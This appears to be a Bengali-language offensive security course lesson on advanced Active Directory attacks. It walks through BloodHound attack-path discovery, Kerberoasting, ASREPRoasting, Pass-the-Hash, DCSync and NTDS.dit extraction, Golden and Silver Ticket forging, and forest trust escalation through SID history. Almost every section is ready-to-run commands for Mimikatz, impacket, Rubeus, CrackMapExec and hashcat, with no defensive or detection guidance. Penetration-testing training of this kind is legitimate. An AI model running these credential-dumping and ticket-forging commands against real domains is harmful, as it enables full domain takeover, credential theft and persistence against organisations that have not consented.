# ক্লাস ১৯: Active Directory Advanced Attacks — DCSync, Golden Ticket ও Forest Attacks 🏰

> **লেভেল:** Elite | **প্রয়োজনীয় জ্ঞান:** Windows, AD basics, Kerberos fundamentals

---

## 🎯 এই ক্লাসে যা শিখবেন

- Kerberoasting ও ASREPRoasting
- Pass-the-Hash / Pass-the-Ticket
- DCSync — Domain Controller থেকে credentials dump
- Golden Ticket ও Silver Ticket
- Active Directory Forest / Trust attacks
- BloodHound দিয়ে attack path analysis

---

## ১. BloodHound — Attack Path Discovery

```bash
# BloodHound = AD attack path visualization (Graph database)
# "Domain User → Domain Admin" path কিভাবে যাবেন খুঁজে দেয়

# ─── Data Collection ────────────────────────────────────────
# SharpHound (Windows):
.\SharpHound.exe -c All --zipfilename bloodhound.zip

# BloodHound.py (Linux / no domain join):
pip3 install bloodhound
bloodhound-python -u alice -p Password123 -d corp.local -c All
# → JSON files তৈরি হবে

# ─── BloodHound GUI Setup ────────────────────────────────
# Docker:
docker run -itd \
  -p 7474:7474 -p 7687:7687 \
  -e NEO4J_AUTH=neo4j/bloodhound \
  neo4j:latest

# BloodHound app download: github.com/BloodHoundAD/BloodHound

# ─── Key Cypher Queries ──────────────────────────────────
# Domain Admin পেতে সবচেয়ে সহজ path:
MATCH p=shortestPath((u:User {enabled:true})-[*1..]->(g:Group {name:"DOMAIN ADMINS@CORP.LOCAL"}))
RETURN p

# Kerberoastable users:
MATCH (u:User {hasspn:true}) RETURN u

# AS-REP Roastable:
MATCH (u:User {dontreqpreauth:true}) RETURN u
```

---

## ২. Kerberoasting

```bash
# Service Account এর TGS ticket চুরি → offline crack

# ─── Linux (impacket): ───────────────────────────────────
GetUserSPNs.py corp.local/alice:Password123 -dc-ip DC_IP -request

# ─── Windows (PowerView): ────────────────────────────────
Import-Module .\PowerView.ps1
Get-DomainUser -SPN | Get-DomainSPNTicket -OutputFormat Hashcat

# ─── Rubeus: ─────────────────────────────────────────────
.\Rubeus.exe kerberoast /format:hashcat /outfile:hashes.txt

# ─── Crack (hashcat): ─────────────────────────────────────
hashcat -a 0 -m 13100 hashes.txt /usr/share/wordlists/rockyou.txt
hashcat -a 0 -m 13100 hashes.txt wordlist.txt --rules-file best64.rule
# → Password পেলে: Service → Domain Admin path আছে?
```

---

## ৩. ASREPRoasting

```bash
# Pre-auth disabled user → TGT এর encrypted part crack করুন
# (password জানার দরকার নেই!)

# ─── Linux: ──────────────────────────────────────────────
GetNPUsers.py corp.local/ -usersfile users.txt -format hashcat -dc-ip DC_IP
# অথবা:
GetNPUsers.py corp.local/alice:Password123 -dc-ip DC_IP -request

# ─── Windows (Rubeus): ────────────────────────────────────
.\Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt

# ─── Crack: ──────────────────────────────────────────────
hashcat -a 0 -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
```

---

## ৪. Pass-the-Hash (PtH)

```bash
# NTLM hash চুরি করুন → password crack ছাড়াই authenticate!

# ─── NTLM Hash dump (local admin থাকলে): ────────────────
# Mimikatz (Windows):
sekurlsa::logonpasswords  # memory থেকে passwords
lsadump::sam              # SAM database থেকে
lsadump::dcsync /domain:corp.local /user:Administrator  # DCSync

# ─── PtH Attack ──────────────────────────────────────────
# impacket:
psexec.py -hashes :NTLM_HASH Administrator@TARGET_IP
smbexec.py -hashes :NTLM_HASH Administrator@TARGET_IP
wmiexec.py -hashes :NTLM_HASH Administrator@TARGET_IP

# CrackMapExec (CME):
crackmapexec smb TARGET_SUBNET -u Administrator -H NTLM_HASH --exec-method smbexec -x "whoami"

# Spray across network:
crackmapexec smb 192.168.1.0/24 -u Administrator -H NTLM_HASH
# → pwned ✓ দেখলে সেই machine এ hash কাজ করে!
```

---

## ৫. DCSync — Domain Controller থেকে Credentials Dump

```bash
# DCSync = DC থেকে replication request পাঠিয়ে credentials নামান
# দরকার: Replicating Directory Changes + Replicating Directory Changes All permission

# ─── Mimikatz দিয়ে: ───────────────────────────────────────
# (Domain Admin থেকে বা DCSync permission থেকে)
lsadump::dcsync /domain:corp.local /all  # সব users এর hash!
lsadump::dcsync /domain:corp.local /user:krbtgt  # krbtgt hash!

# ─── Impacket দিয়ে (Linux থেকে): ─────────────────────────
secretsdump.py corp.local/admin:Password123@DC_IP
# অথবা hash দিয়ে:
secretsdump.py -hashes :ADMIN_HASH corp.local/admin@DC_IP

# Output:
# Administrator:500:LMHash:NTLMHash:::
# krbtgt:502:LMHash:NTLMHash:::  ← এটা পেলে Golden Ticket!

# ─── Volume Shadow Copy দিয়ে NTDS.dit ───────────────────
# DC তে (local admin হলে):
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\NTDS.dit C:\temp\
reg save HKLM\SYSTEM C:\temp\system.hive

# Linux এ extract:
secretsdump.py -ntds ntds.dit -system system.hive LOCAL
```

---

## ৬. Golden Ticket

```bash
# Golden Ticket = krbtgt hash দিয়ে যেকোনো user এর TGT তৈরি!
# Domain এ god-mode — যেকোনো user হয়ে যান!

# Prerequisites:
# 1. krbtgt NTLM hash (DCSync থেকে)
# 2. Domain SID

# ─── Domain SID পান: ─────────────────────────────────────
lookupsid.py corp.local/alice:Password123@DC_IP | grep "Domain SID"
# S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX

# ─── Mimikatz দিয়ে Golden Ticket: ────────────────────────
kerberos::golden \
  /domain:corp.local \
  /sid:S-1-5-21-XXXXXXXXXX-XXXXXXXXXX-XXXXXXXXXX \
  /krbtgt:KRBTGT_NTLM_HASH \
  /user:Administrator \
  /groups:512 \  ← Domain Admins group (512)
  /id:500 \
  /ptt           ← Pass-the-ticket (current session এ inject)

# ─── Ticket দিয়ে DC access: ──────────────────────────────
dir \\DC.corp.local\C$  # Success!
psexec.exe \\DC.corp.local cmd

# ─── Impacket দিয়ে: ────────────────────────────────────────
ticketer.py -nthash KRBTGT_HASH -domain-sid S-1-5-21-... \
  -domain corp.local Administrator

export KRB5CCNAME=Administrator.ccache
smbclient.py -k -no-pass \\\\DC.corp.local\\C$
```

---

## ৭. Silver Ticket

```bash
# Silver Ticket = Service Account hash দিয়ে specific service এর TGS তৈরি
# Golden Ticket এর চেয়ে stealth — DC communication নেই!

# ─── Target: CIFS/HOST service ────────────────────────────
python3 ticketer.py \
  -nthash SERVICE_ACCOUNT_NTLM_HASH \
  -domain-sid S-1-5-21-... \
  -domain corp.local \
  -spn cifs/TARGET_SERVER.corp.local \
  FakeUser  # যেকোনো username!

export KRB5CCNAME=FakeUser.ccache
smbclient.py -k -no-pass \\\\TARGET_SERVER.corp.local\\C$

# ─── HOST SPN → PSExec: ──────────────────────────────────
python3 ticketer.py -nthash HASH -domain-sid SID \
  -domain corp.local -spn host/TARGET.corp.local Administrator
psexec.py -k -no-pass TARGET.corp.local
```

---

## ৮. Forest Trust Attacks

```bash
# Cross-Forest Attack: একটি forest compromise → অন্য forest access

# ─── Child Domain → Parent Domain পার হওয়া ────────────────
# Child Domain DA আছে → Parent Domain Enterprise Admin পাওয়া
# SID History এর মাধ্যমে:

# Child krbtgt hash দরকার:
lsadump::dcsync /domain:child.corp.local /user:krbtgt

# Parent Domain SID পান:
lookupsid.py corp.local/alice@parent-dc | grep "Domain SID"

# Enterprise Admins SID = Parent_SID-519:
ENTERPRISE_ADMINS_SID = f"{PARENT_DOMAIN_SID}-519"

# Golden Ticket with extra SID (SID History inject!):
python3 ticketer.py \
  -nthash CHILD_KRBTGT_HASH \
  -domain-sid CHILD_DOMAIN_SID \
  -domain child.corp.local \
  -extra-sid ENTERPRISE_ADMINS_SID \
  -user Administrator

# → Parent Domain Enterprise Admin হয়ে গেলেন!

# ─── Trust Ticket Attack ─────────────────────────────────
# Parent ↔ Child trust ticket:
lsadump::trust /patch  # trust key পান
kerberos::golden /domain:child.corp.local \
  /sid:CHILD_SID /sids:ENTERPRISE_ADMINS_SID \
  /rc4:TRUST_KEY /user:Administrator /service:krbtgt \
  /target:corp.local /ptt
```

---

## ✅ চেকলিস্ট

- [ ] BloodHound setup করে AD map করেছি
- [ ] Kerberoasting সফলভাবে করেছি ও hash crack করেছি
- [ ] ASREPRoasting করেছি
- [ ] Pass-the-Hash দিয়ে lateral move করেছি
- [ ] DCSync করে krbtgt hash পেয়েছি
- [ ] Golden Ticket তৈরি করে DC access করেছি
- [ ] Silver Ticket concept বুঝি
- [ ] Forest trust attack concept বুঝি

---

[⬅️ Class 18: Kubernetes](class-18.md) | [🏠 হোম](README.md) | [➡️ Class 20: AD Persistence](class-20.md)
